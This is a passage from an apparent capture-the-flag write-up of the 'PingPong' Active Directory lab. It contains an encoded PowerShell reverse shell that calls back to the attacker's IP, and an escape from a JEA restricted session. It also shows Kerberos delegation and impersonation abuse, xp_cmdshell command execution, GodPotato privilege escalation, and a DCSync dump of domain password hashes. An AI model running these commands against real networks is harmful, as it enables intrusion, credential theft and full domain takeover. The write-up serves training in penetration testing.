evil-winrm-py PS (JEA)>
```

also on of the best thing i found is we can skip the function by using `&` operator
```Powershell
evil-winrm-py PS (JEA)> function gl {get-location}; gl
C:\Users\Pong_gMSA$\Documents
evil-winrm-py PS (JEA)>
```

now we can use reverse shell to get proper-shell : ) by the escaping method from G.O.A.T 0xdf
`Terminal-1`
```bash
evil-winrm-py PS (JEA)> &{ cmd.exe /c 'powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4Ad
AAoACIAMQAwAC4AMQAwAC4AMQA3AC4AMQAxADcAIgAsADQANAA1ACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACA
AMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuA
GUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAB
yAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAY
QBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQ
AaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0A
GUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA==' }
```

to catch the reverse shell we can use `nc` : )
`Terminal 2`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ rlwrap nc -lvnp 445
listening on [any] 445 ...
connect to [10.10.17.117] from (UNKNOWN) [10.129.104.40] 61550

PS C:\Users\Pong_gMSA$\Documents> 
```

we can see all the configuration module on JEA nothing specific 
```bash
PS C:\Users\Pong_gMSA$\Documents> ls


    Directory: C:\Users\Pong_gMSA$\Documents


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----         1/30/2026   9:09 AM           1215 ITAccess.psrc                                                        
-a----         1/20/2026   8:04 AM           1004 JEAconfig_backup.pssc                                                


PS C:\Users\Pong_gMSA$\Documents> cat ITAccess.psrc
@{
    # Metadata
    GUID = 'b6f3b4e1-9a2e-4c0a-9c8e-0e1b5a9f1234'
    Author = 'Administrator'
    CompanyName = 'Ping.htb'
    
    VisibleCmdlets = @(
        # Services
        'Get-Service',
        'Restart-Service',

        # Event logs
        'Get-EventLog',

        # History
        'Get-History',

        # Networking
        'Get-NetIPConfiguration',
        'Get-NetIPAddress',
        'Get-NetRoute',
        'Test-Connection',
        'Resolve-DnsName'
    )

    VisibleAliases = @(
        @{
            Name        = 'history'
            Definition  = 'Get-History'
        }
    )

    VisibleExternalCommands = @(
        'ipconfig.exe',
        'ping.exe',
        'tracert.exe',
        'nslookup.exe'
    )

    VisibleProviders = @(
        'FileSystem'
    )

    CommandDefinitions = @(
        @{
            Name = 'Restart-Service'
            Parameters = @{
                Name = @{
                    ValidateSet = 'Spooler', 'W32Time'
                }
            }
        }
    )

    LanguageMode = 'NoLanguage'

    ModulesToImport = @(
        'Microsoft.PowerShell.Management',
        'NetTCPIP'
    )
}
PS C:\Users\Pong_gMSA$\Documents> ls


    Directory: C:\Users\Pong_gMSA$\Documents


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----         1/30/2026   9:09 AM           1215 ITAccess.psrc                                                        
-a----         1/20/2026   8:04 AM           1004 JEAconfig_backup.pssc                                                


PS C:\Users\Pong_gMSA$\Documents> cat JEAconfig_backup.pssc
###
@{

# Version number of the schema used for this document
SchemaVersion = '2.0.0.0'

# ID used to uniquely identify this document
GUID = '54906d16-7873-47d3-81f1-fc8d29748ecf'

# Author of this document
Author = 'Pong\C.Carlssen'

# Description of the functionality provided by these settings
# Description = ''

# Session type defaults to apply for this session configuration. Can be 'RestrictedRemoteServer' (recommended), 'Empty', or 'Default'
SessionType = 'RestrictedRemoteServer'

# Directory to place session transcripts for this session configuration
TranscriptDirectory = 'C:\ProgramData\JEAConfiguration\Transcripts'

# Whether to run this session configuration as the machine's (virtual) administrator account
RunAsVirtualAccount = $true

# User roles (security groups), and the role capabilities that should be applied to them when applied to a session
RoleDefinitions = @{
    'Author = 'Pong\C.Carlssen' = @{
        'RoleCapabilities' = 'ITAccess' } }

}
PS C:\Users\Pong_gMSA$\Documents> 
```
After bit of enumeration
```Powershell
PS C:\Users\Pong_gMSA$\Documents> type C:\Users\Pong_gMSA$\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```
![PingPong screenshot 05](../../assets/images/pingpong-05.png)

found an new credential for the user `c.carlssen : A()DUJ!@414`

##  c.carlssen

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc smb 192.168.2.2 -u 'c.carlssen' -p 'A()DUJ!@414' -k
SMB         192.168.2.2     445    DC2              [*]  x64 (name:DC2) (domain:pong.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         192.168.2.2     445    DC2              [+] pong.htb\c.carlssen:A()DUJ!@414
```
![PingPong screenshot 06](../../assets/images/pingpong-06.png)

we can also see carlssen do have remote session which we can use the kerberose to authenticate

we can request the TGT ticket with nxc command we have been using then export the ticket and authenticate
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ evil-winrm-py -i dc2.pong.htb -k
          _ _            _                             
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _ 
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to 'dc2.pong.htb:5985' as 'c.carlssen@PONG.HTB'
evil-winrm-py PS C:\Users\C.Carlssen\DESKTOP> cat user.txt
13f11028fde888ace783d86ccba0d072
evil-winrm-py PS C:\Users\C.Carlssen\DESKTOP>
```

we can capture our first user flag : ) , we can try to also authenticate with the `c.carlsen` to get mssql service
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ impacket-mssqlclient -k pong.htb/c.carlssen@dc2.pong.htb -no-pass -dc-ip 192.168.2.2 -debug
/usr/lib/python3/dist-packages/impacket/mssql/version.py:182: SyntaxWarning: 'return' in a 'finally' block
  return string
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[+] Impacket Library Installation Path: /usr/lib/python3/dist-packages/impacket
[*] Encryption required, switching to TLS
[+] Using Kerberos Cache: /home/penguin/OSCP/PingPong/c.carlssen.ccache
[+] SPN MSSQLSVC/DC2.PONG.HTB:1433@PONG.HTB not found in cache
[+] AnySPN is True, looking for another suitable SPN
[+] Returning cached credential for HTTP/DC2.PONG.HTB@PONG.HTB
[+] Using TGS from cache
[+] Changing sname from http/dc2.pong.htb@PONG.HTB to MSSQLSVC/DC2.PONG.HTB:1433@PONG.HTB and hoping for the best
[+] Computed tls-unique CBT token: 8830fbbb90f542e421f57c2ab7992791
[-] ERROR(DC2): Line 1: Login failed. The login is from an untrusted domain and cannot be used with Integrated authentication.
```
as we can see the spn of the service account is `MSSQLSVC/DC2.PONG.HTB` but its try to use the one with port 

First we need to request an TGT  
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc smb 192.168.2.2 -u 'c.carlssen' -p 'A()DUJ!@414' -k --generate-tgt /home/penguin/OSCP/PingPong/c.carlssen
SMB         192.168.2.2     445    DC2              [*]  x64 (name:DC2) (domain:pong.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         192.168.2.2     445    DC2              [+] pong.htb\c.carlssen:A()DUJ!@414 
SMB         192.168.2.2     445    DC2              [+] TGT saved to: /home/penguin/OSCP/PingPong/c.carlssen.ccache
SMB         192.168.2.2     445    DC2              [+] Run the following command to use the TGT: export KRB5CCNAME=/home/penguin/OSCP/PingPong/c.carlssen.ccache
```
then we can request an service ticket with `altserive` which rewrites `sname` inside an ticket after which has been issued  KDC

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ impacket-getST -spn 'MSSQLSvc/dc2.pong.htb' -altservice 'MSSQLSvc/dc2.pong.htb:1433' -k -no-pass -dc-ip 192.168.2.2 pong.htb/c.carlssen
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Getting ST for user
[*] Changing service from MSSQLSvc/dc2.pong.htb@PONG.HTB to MSSQLSvc/dc2.pong.htb:1433@PONG.HTB
[*] Saving ticket in c.carlssen@MSSQLSvc_dc2.pong.htb:1433@PONG.HTB.ccache
```
then we can export the ticket
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=/home/penguin/OSCP/PingPong/c.carlssen_mssql.ccache

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ klist
Ticket cache: FILE:/home/penguin/OSCP/PingPong/c.carlssen_mssql.ccache
Default principal: c.carlssen@PONG.HTB

Valid starting     Expires            Service principal
11/23/26 10:13:25  11/23/26 20:12:27  MSSQLSvc/dc2.pong.htb:1433@PONG.HTB
        renew until 11/24/26 10:12:26
```

after that we can login to mssql as guest , with `carlssen` TGS ticket
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ impacket-mssqlclient -k -no-pass -dc-ip 192.168.2.2 -windows-auth pong.htb/c.carlssen@dc2.pong.htb
/usr/lib/python3/dist-packages/impacket/mssql/version.py:182: SyntaxWarning: 'return' in a 'finally' block
  return string
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC2): Line 1: Changed database context to 'master'.
[*] INFO(DC2): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (pong\C.Carlssen  guest@master)> 
```

we can also see that their is two users who are sql-admin ![PingPong screenshot 07](../../assets/images/pingpong-07.png)

we can also use ldap to query this information
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap 192.168.2.2 -u 'c.carlssen' -p 'A()DUJ!@414' -k --query "(cn=Database Admins)" "member"
LDAP        192.168.2.2     389    DC2              [*] None (name:DC2) (domain:pong.htb) (signing:None) (channel binding:No TLS cert) (NTLM:False)
LDAP        192.168.2.2     389    DC2              [+] pong.htb\c.carlssen:A()DUJ!@414 
LDAP        192.168.2.2     389    DC2              [+] Response for object: CN=Database Admins,CN=Users,DC=pong,DC=htb
LDAP        192.168.2.2     389    DC2              member               CN=C.Adam,CN=Users,DC=pong,DC=htb
LDAP        192.168.2.2     389    DC2                                   CN=P.Reiner,CN=Users,DC=pong,DC=htb
```
then we can set RBCD which grants Pong_gMSA delegate rights on svc_sql
```bash
bloodyAD --host dc2.pong.htb -d pong.htb -u 'c.adm@pong.htb' -k add rbcd svc_sql 'Pong_gMSA$'
```

after that we can request an ticket as `C.adam` also we need to import the ticket 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=/home/penguin/OSCP/PingPong/'Pong_gMSA$.ccache'

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ klist
Ticket cache: FILE:/home/penguin/OSCP/PingPong/Pong_gMSA$.ccache
Default principal: Pong_gMSA$@PONG.HTB

Valid starting     Expires            Service principal
11/23/26 05:03:47  11/23/26 15:03:47  krbtgt/PONG.HTB@PONG.HTB
        renew until 11/24/26 05:03:46
11/23/26 05:04:08  11/23/26 15:03:47  krbtgt/PING.HTB@PONG.HTB
        renew until 11/24/26 05:03:46
11/23/26 05:04:33  11/23/26 15:03:47  HTTP/dc1.ping.htb@PING.HTB
        renew until 11/24/26 05:03:46
11/23/26 05:05:20  11/23/26 15:03:47  WSMAN/dc1.ping.htb@PING.HTB
        renew until 11/24/26 05:03:46
11/23/26 05:05:23  11/23/26 15:03:47  cifs/dc1.ping.htb@PING.HTB
        renew until 11/24/26 05:03:46
11/23/26 05:12:15  11/23/26 15:03:47  http/dc1.ping.htb@PING.HTB
        renew until 11/24/26 05:03:46
        
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ impacket-getST -spn 'MSSQLSvc/dc2.pong.htb' -altservice 'MSSQLSvc/dc2.pong.htb:1433' -impersonate c.adam  -k -no-pass -dc-ip 192.168.2.2 pong.htb/'Pong_gMSA$'

Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Impersonating c.adam
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Changing service from MSSQLSvc/dc2.pong.htb@PONG.HTB to MSSQLSvc/dc2.pong.htb:1433@PONG.HTB
[*] Saving ticket in c.adam@MSSQLSvc_dc2.pong.htb:1433@PONG.HTB.ccache
```

then i am changing the ticket-name for me to easily export
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ mv c.adam@MSSQLSvc_dc2.pong.htb\:1433@PONG.HTB.ccache c.adam_mssql.ccache 
```
then export the ticket and authenticate as `c.adam`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=c.adam_mssql.ccache 

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ klist
Ticket cache: FILE:c.adam_mssql.ccache
Default principal: c.adam@pong.htb

Valid starting     Expires            Service principal
11/23/26 10:37:45  11/23/26 15:03:47  MSSQLSvc/dc2.pong.htb:1433@PONG.HTB
        renew until 11/24/26 05:03:46
        
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ impacket-mssqlclient -k -no-pass -dc-ip 192.168.2.2 -windows-auth pong.htb/c.adam@dc2.pong.htb
/usr/lib/python3/dist-packages/impacket/mssql/version.py:182: SyntaxWarning: 'return' in a 'finally' block
  return string
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC2): Line 1: Changed database context to 'master'.
[*] INFO(DC2): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (pong\C.Adam  dbo@master)> 
```

then we can enable xp_cmdshell and  successfully we can get remote code execution
```bash
SQL (pong\C.Adam  dbo@master)> EXEC sp_configure 'show advanced options', 1;
INFO(DC2): Line 196: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (pong\C.Adam  dbo@master)> RECONFIGURE;
SQL (pong\C.Adam  dbo@master)> EXEC sp_configure 'xp_cmdshell', 1;
INFO(DC2): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (pong\C.Adam  dbo@master)> RECONFIGURE;
SQL (pong\C.Adam  dbo@master)> 
SQL (pong\C.Adam  dbo@master)> EXEC xp_cmdshell 'whoami';
output 
------------   
pong\svc_sql   
NULL              
```

### Priv escalation as svc_sql

i tried the reverse shell but doesnt seems to connect back 
```bash
[!] Press help for extra shell commands
SQL (pong\C.Adam  dbo@master)> EXEC xp_cmdshell 'ping -n 5 10.10.17.117';
output                                                       
----------------------------------------------------------   
NULL                                                         
Pinging 10.10.17.117 with 32 bytes of data:                  
Request timed out.                                           
Request timed out.                                           
Request timed out.                                           
Request timed out.                                           
Request timed out.                                           
NULL                                                         
Ping statistics for 10.10.17.117:                            
    Packets: Sent = 5, Received = 0, Lost = 5 (100% loss),
```
so lets try to enumerate with the given shell
```bash
SQL (pong\C.Adam  dbo@master)> EXEC xp_cmdshell 'whoami/all';
output
------------------------------------------------------------------------------------------------------------------------------------------------------------------------------   
NULL
USER INFORMATION
----------------
NULL
User Name    SID                                                                                                                                                                 
============ ==============================================                                                                                                                      
pong\svc_sql S-1-5-21-2410575906-3092493790-2123333151-1119
NULL
NULL
GROUP INFORMATION
-----------------
NULL
Group Name                                 Type             SID                                                             Attributes
========================================== ================ =============================================================== ==================================================   
Everyone                                   Well-known group S-1-1-0                                                         Mandatory group, Enabled by default, Enabled group   
BUILTIN\Users                              Alias            S-1-5-32-545                                                    Mandatory group, Enabled by default, Enabled group   
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554                                                    Mandatory group, Enabled by default, Enabled group   
NT AUTHORITY\SERVICE                       Well-known group S-1-5-6                                                         Mandatory group, Enabled by default, Enabled group   
CONSOLE LOGON                              Well-known group S-1-2-1                                                         Mandatory group, Enabled by default, Enabled group   
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                                        Mandatory group, Enabled by default, Enabled group   
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                                        Mandatory group, Enabled by default, Enabled group   
NT SERVICE\MSSQLSERVER                     Well-known group S-1-5-80-3880718306-3832830129-1677859214-2598158968-1052248003 Enabled by default, Enabled group, Group owner       
LOCAL                                      Well-known group S-1-2-0                                                         Mandatory group, Enabled by default, Enabled group   
Authentication authority asserted identity Well-known group S-1-18-1                                                        Mandatory group, Enabled by default, Enabled group   
Mandatory Label\High Mandatory Level       Label            S-1-16-12288                                                                                                         
NULL
NULL
PRIVILEGES INFORMATION
----------------------
NULL
Privilege Name                Description                               State
============================= ========================================= ========                                                                                                 
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeMachineAccountPrivilege     Add workstations to domain                Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
NULL
NULL
USER CLAIMS INFORMATION
-----------------------
NULL
User claims unknown.
NULL
Kerberos support for Dynamic Access Control on this device has been disabled.
NULL
SQL (pong\C.Adam  dbo@master)> 
```

we can see we `SeImpersonatePrivilege` which we can abuse with godpotatoe to escalate the privilege

We can authenticate as `carlssen` and `Godpotatoe` elevate the privilege
```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack]
└─$ evil-winrm-py -i dc2.pong.htb -k
          _ _            _                             
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _ 
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to 'dc2.pong.htb:5985' as 'c.carlssen@PONG.HTB'
evil-winrm-py PS C:\Users\C.Carlssen\Documents> cd C:\Temp
evil-winrm-py PS C:\Temp> upload GodPotato-NET4.exe
Uploading /home/penguin/Downloads/BloodHound/Collectors/GhostPack/GodPotato-NET4.exe: 100%|█████████████████████████████████████████████████████| 56.0k/56.0k [00:00<00:00, 72.8kB/s]
[+] File uploaded successfully as: C:\Temp\GodPotato-NET4.exe
evil-winrm-py PS C:\Temp> ls


    Directory: C:\Temp


Mode                 LastWriteTime         Length Name                                                                  
----                 -------------         ------ ----                                                                  
-a----        11/23/2026   3:20 AM          57344 GodPotato-NET4.exe                                                    


evil-winrm-py PS C:\Temp> move-item gp.exe
Cannot find path 'C:\Temp\gp.exe' because it does not exist.
evil-winrm-py PS C:\Temp> Rename-item GodPotato-NET4.exe gp.exe
evil-winrm-py PS C:\Temp> ls


    Directory: C:\Temp


Mode                 LastWriteTime         Length Name                                                                  
----                 -------------         ------ ----                                                                  
-a----        11/23/2026   3:20 AM          57344 gp.exe

```


as well we can give everyone universal write to everyone to the folder
```bash
evil-winrm-py PS C:\temp> icacls C:\Temp /grant Everyone:F /T
processed file: C:\Temp
processed file: C:\Temp\gp.exe
processed file: C:\Temp\nc.exe
Successfully processed 3 files; Failed processing 0 files
evil-winrm-py PS C:\temp> exit
```

then we can execute it svc_sql shell
```bash
SQL (pong\C.Adam  dbo@master)> EXEC xp_cmdshell 'C:\Temp\gp.exe -cmd "cmd /c whoami"';
output                                                                                   
--------------------------------------------------------------------------------------   
[*] CombaseModule: 0x140718131445760
[*] DispatchTable: 0x140718134032712
[*] UseProtseqFunction: 0x140718133325344
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\f28c5067-b253-4567-a2aa-bc3abf9876a6\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000cc02-07c4-ffff-c4d2-1d2320c0b98d
[*] DCOM obj OXID: 0xcfcb801767c0e426
[*] DCOM obj OID: 0x20b4293850665757
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 916 Token:0x760  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation   
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3760
nt authority\system                                                                      
NULL                                                                             
```

it worked perfectly then we can add the `c.carlssen ` user to the administrator group
```bash
SQL (-@master)> EXEC xp_cmdshell 'C:\Temp\gp.exe -cmd "cmd /c net group \"Domain Admins\" c.carlssen /add /domain"';
```
then we can verify it
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap 192.168.2.2 -u 'c.carlssen' -p 'A()DUJ!@414' -k --groups 'Domain Admins'
LDAP        192.168.2.2     389    DC2              [*] None (name:DC2) (domain:pong.htb) (signing:None) (channel binding:No TLS cert) (NTLM:False)
LDAP        192.168.2.2     389    DC2              [+] pong.htb\c.carlssen:A()DUJ!@414 (Pwn3d!)
LDAP        192.168.2.2     389    DC2              Administrator
LDAP        192.168.2.2     389    DC2              C.Carlssen
```
we can re-request the TGT with new privileges added and export the ticket

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc smb 192.168.2.2 -u 'c.carlssen' -p 'A()DUJ!@414' -k --generate-tgt /home/penguin/OSCP/PingPong/c.carlssen
SMB         192.168.2.2     445    DC2              [*]  x64 (name:DC2) (domain:pong.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         192.168.2.2     445    DC2              [+] pong.htb\c.carlssen:A()DUJ!@414 (Pwn3d!)
SMB         192.168.2.2     445    DC2              [+] TGT saved to: /home/penguin/OSCP/PingPong/c.carlssen.ccache
SMB         192.168.2.2     445    DC2              [+] Run the following command to use the TGT: export KRB5CCNAME=/home/penguin/OSCP/PingPong/c.carlssen.ccache

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=/home/penguin/OSCP/PingPong/c.carlssen.ccache

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ klist
Ticket cache: FILE:/home/penguin/OSCP/PingPong/c.carlssen.ccache
Default principal: c.carlssen@PONG.HTB

Valid starting     Expires            Service principal
11/23/26 11:50:20  11/23/26 21:50:20  krbtgt/PONG.HTB@PONG.HTB
        renew until 11/24/26 11:50:20
```

Now we can do the DCSync attack
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ impacket-secretsdump -k -no-pass -dc-ip 192.168.2.2 'pong.htb/c.carlssen@dc2.pong.htb' 
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xdee71f7ea0e118519be7765b9db41a65
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:a24454d98e39a4a6d022b5d3e64c9e71:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
pong\DC2$:plain_password_hex:64349515ca8aa48c1bda29023b423f5a8f46f50e2f28b37107f445781b64697dedd29b93a3b87e4acd6c624f9007a491512fce15fe7a59aacaea270c93c5c428464f0f730aebcc66bbadb36a93afa8cb82656e5ac1ab01d69bcccb030934f774bd0131135528f790883abfd3d00588a8600fd24cd722c0a4bc47ba43236d430caf04de2fc8410943e18a9a082df054429bf31043d6f69387bc43a855e3e550950054967cba3895bb36794c52aa78d2aa7e04e6e4c8adea63bd5b23146f055792c5bc3aa444abd35f2df404fff90989cfcc7fbc68f7f12174f77b454cbec13f206608970f5737350ff2ebf0acc8f440a8
pong\DC2$:aad3b435b51404eeaad3b435b51404ee:e12246a7e57232eec29791ba3273a5b9:::
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x3fc94174d83a1bc9db957259e29130a9e19ccbef
dpapi_userkey:0xaa394100f064e1d1a6e0ad4366e0ea391358ba52
[*] NL$KM 
 0000   04 44 D9 97 85 D7 4A 1F  C5 A3 4E 26 3C 19 05 D1   .D....J...N&<...
 0010   D9 A3 20 EA 3A B3 AA A2  AC B1 30 76 BE 34 25 11   .. .:.....0v.4%.
 0020   27 03 89 80 C7 2C C3 FF  36 71 63 EA 9C ED 92 C7   '....,..6qc.....
 0030   8C 3B 31 75 38 96 2B 6E  D9 DB 61 30 D9 11 B3 63   .;1u8.+n..a0...c
NL$KM:0444d99785d74a1fc5a34e263c1905d1d9a320ea3ab3aaa2acb13076be34251127038980c72cc3ff367163ea9ced92c78c3b317538962b6ed9db6130d911b363
[*] _SC_MSSQLSERVER 
PONG\svc_sql:This!IsAServi@ceA1231ccount
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0b8ebfb6e9972babf9c01311748261a8:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:2850c6e9dfa66b220c3e013edbb23580:::
C.Carlssen:1110:aad3b435b51404eeaad3b435b51404ee:e15edce7e905644a94f0c34a0b05104e:::
M.Sun:1111:aad3b435b51404eeaad3b435b51404ee:deccbc15ace5cbf2d902f441783f1115:::
Z.Zhen:1112:aad3b435b51404eeaad3b435b51404ee:df023cb090b82c55e3e18e5fbc7f9bc3:::
A.Pearson:1113:aad3b435b51404eeaad3b435b51404ee:9a9250fa13ba7f4c25e1a5576f5b8a03:::
P.Sanchez:1114:aad3b435b51404eeaad3b435b51404ee:5261d93d06680fc00db5454eff3bcfc0:::
H.Gordon:1115:aad3b435b51404eeaad3b435b51404ee:2dc83c2f510d420be2bf3692e9cb7371:::
P.Reiner:1116:aad3b435b51404eeaad3b435b51404ee:6fa016af828999bda0e26861e00afb31:::
C.Adam:1117:aad3b435b51404eeaad3b435b51404ee:3dbc49f649cd0ed23ecd7d5071bcf00b:::
R.Rupert:1118:aad3b435b51404eeaad3b435b51404ee:8960e808108c23470cea0551d0399e8f:::
svc_sql:1119:aad3b435b51404eeaad3b435b51404ee:9e5de13bde362ad5cc68a49d26301c3b:::
svc_print:1120:aad3b435b51404eeaad3b435b51404ee:e21d90eb3c651f4bfdf6606a4c07ffd5:::
svc_ldap:1121:aad3b435b51404eeaad3b435b51404ee:f49491f9d40172069146a9c907e4d510:::
R.Martinelli:1124:aad3b435b51404eeaad3b435b51404ee:d60fc26a0569b953a5cebd1392232630:::
DC2$:1000:aad3b435b51404eeaad3b435b51404ee:e12246a7e57232eec29791ba3273a5b9:::
Pong_gMSA$:1123:aad3b435b51404eeaad3b435b51404ee:374f39ac85f018a38f7d0e4ecffbf1df:::
